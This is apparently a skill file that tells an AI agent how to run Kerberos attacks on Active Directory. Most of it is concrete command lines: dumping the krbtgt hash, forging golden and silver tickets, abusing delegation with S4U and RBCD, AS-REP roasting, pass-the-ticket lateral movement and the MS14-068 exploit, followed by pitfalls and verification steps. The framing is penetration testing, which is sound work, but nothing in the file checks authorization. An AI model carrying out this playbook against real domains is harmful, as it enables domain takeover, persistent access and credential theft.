---
name: kerberos-attacks
description: Kerberos attacks - golden/silver tickets, delegation, AS-REP, PTT
version: 0.1.0
author: 0xzyd
license: MIT
platforms: [linux, macos, windows]
metadata:
  hermes:
    tags: [kerberos, golden-ticket, silver-ticket, delegation, rbcd, asrep-roasting, pass-the-ticket, krbtgt, impacket, ms14-068]
    related_skills: [active-directory-lab, password-attacks, network-pivot, infra-pentest]
---

# Kerberos Attacks

Ticket-level AD attack workflow: forge, roast, and abuse delegation. Roasting basics (enumeration-level Kerberoasting/AS-REP) live in active-directory-lab — this skill goes deeper once you hold key material (krbtgt, service NTLM) or a delegation primitive.

## When to Use

- You hold krbtgt's NT hash (secretsdump output, DCSync) and need persistent DA access that survives password resets.
- A user/account has unconstrained, constrained, or resource-based constrained delegation configured (BloodHound edges or `Get-DomainObject -Properties msds-*`).
- AS-REP roastable accounts, SPAC-injected silver tickets, or ticket reuse (PTT) across hosts is the objective.

## Procedure

1. **Golden ticket from krbtgt.** Get NT hash via `secretsdump.py <domain>/<admin>@<dc>` (krbtgt line) and domain SID (`lookupsid.py ... | grep 'Domain SIDs'`). Forge: `ticketer.py -nthash <krbtgt_nt> -domain-sid <sid> -domain <domain> <fakeuser>` or mimikatz `kerberos::golden /krbtgt:H /sid:S /domain:d /user:fake /ptt`. *Check:* `klist` shows the forged ticket and `psexec.py <domain>/fakeuser@dc cmd` (or wmiexec) yields a shell quoting the prompt output.
2. **Rotate awareness — krbtgt twice.** One krbtgt reset only invalidates tickets issued with the old hash in one direction. During remediation testing, verify `krbtgt` was reset twice (count passwordLastSet changes or confirm with the customer) before accepting that golden tickets are evicted. *Check:* forged ticket from pre-rotation hash fails `KRB_AP_ERR` / logon failure after the second reset — quote the failure.
3. **Silver tickets (service-only forgery).** Get the service account's NTLM and SPNs (`setspn -L <svc>`). Forge: `ticketer.py -nthash <svc_nt> -domain-sid <sid> -domain <domain> -spn cifs/host.domain -domain-user <anyuser>`; mimikatz `/service:cifs`. Silver tickets bypass the DC entirely — no KDC log, no PAC validation unless enabled. Target CIFS, HTTP, LDAP on a specific host. *Check:* `smbclient.py <domain>/forged@<host>` reads a share without DC contact; ticket in `klist` lacks a DC-issued PAC.
4. **Delegation abuse.** Unconstrained (any DC-facing host with it holds every TGT): compromise it, `Rubeus monitor /interval:5` or `secretsdump` LSASS for imported TGTs, PTT the DA ticket. Constrained/S4U: `GetST.py -spn cifs/<target> -impersonate administrator -hashes :<svc_nt> <domain>/<svc>$ -dc-ip <dc>` — add `-delegate-to`/`-delegate-from` for RBCD chains. RBCD (write rights on `msDS-AllowedToActOnBehalfOfOtherIdentity` for a box you control, e.g. via a weak ACL): `rbcd.py delegate-to-self -t <victim>` then `GetST.py -spn <victim_spn> -impersonate <admin> -hashes :<yours> <domain>/<yours>$`. Convert with `describeTicket.py` / inject with ticket converter. *Check:* `GetST.py` writes a `.ccache`; `KRB5CCNAME=<file> psexec.py <domain>/administrator@<target>` lands a shell.
5. **AS-REP roasting + PTT.** `GetNPUsers.py <domain>/ -usersfile users.txt -no-pass -dc-ip <dc>` — crack hashcat 18200 (see password-attacks); note accounts with `Do not require Kerberos preauthentication` only. Pass-the-ticket: reuse `.ccache`/kirbi on another box — `export KRB5CCNAME=tgt.ccache; psexec.py -k -no-pass <domain>/user@host` — the ticket is bound to the service not the host, so reuse any host with the same SPN. *Check:* one cracked AS-REP password or one PTT lateral shell, command + raw output quoted.
6. **Legacy / cert chain.** MS14-068 (pre-2012 R2 DCs lacking KB3011780): `goldenPac.py <domain>/<user>:<pass>@<dc>` — only after confirming the DC build is vulnerable. Where PKINIT is on, cert-based KDC escalation (Certipy `-pfx`) outranks hashes: route to adcs-attacks. *Check:* MS14-068 attempt only with documented vulnerable build; cert path handoff noted.

## Pitfalls

- Time skew >5 min breaks every ticket — `ntpdate <dc>` before blaming forgeries.
- Golden tickets need domain SID **without** the RID suffix; using the user SID prefix errors out or forges an invalid ticket.
- AES-only domains: NT-hash golden tickets can 401 — grab AES256 keys from secretsdump (`-aesKey`) when that happens.
- Silver tickets carry a PAC-less ticket some services (LDAP with signing) reject — pick CIFS/HTTP first.
- RBCD needs a **machine** account you control (or the right to create one); a plain user account cannot S4U2self.
- `GetST.py -impersonate` fails silently when delegation is only in the *from* direction — verify delegation type in BloodHound edges first.
- Forged `.ccache` on Linux needs correct `KRB5CCNAME` and `/etc/krb5.conf` pointing at the DC, or the ticket never gets offered.

## Verification (MANDATORY)

1. **Fresh reproduce:** in a new session/shell, re-run the winning attack (forgery, S4U, roast) from key material to shell/access, quoting raw tool stdout — no remembered outputs.
2. **Negative control:** re-run the same command with a wrong hash / wrong SPN / pre-auth-enabled account and confirm it fails (`KRB_AP_ERR_BAD_INTEGRITY`, empty `GetNPUsers`); proves the positive result is real key material working, not tool noise.
3. **Artifact check:** after 60 seconds, re-validate the artifact — `klist` still shows the ticket, `.ccache` still authenticates, forged SID matches domain SID; re-inject and re-use once more before reporting.
4. **Classify:** each finding CONFIRMED (reproduced + negative control + artifact stable) or REJECTED; delete REJECTED findings from the report draft before handoff.

## Handoff

- **active-directory-lab** — upstream enumeration, roasting basics, BloodHound pathing that surfaced these primitives.
- **adcs-attacks** — PKINIT/cert-based KDC escalation when certificates beat hashes.
- **password-attacks** — cracking the AS-REP/Kerberoast hashes collected here.
- **network-pivot** — routing traffic into the domain and through hosts reached by PTT.
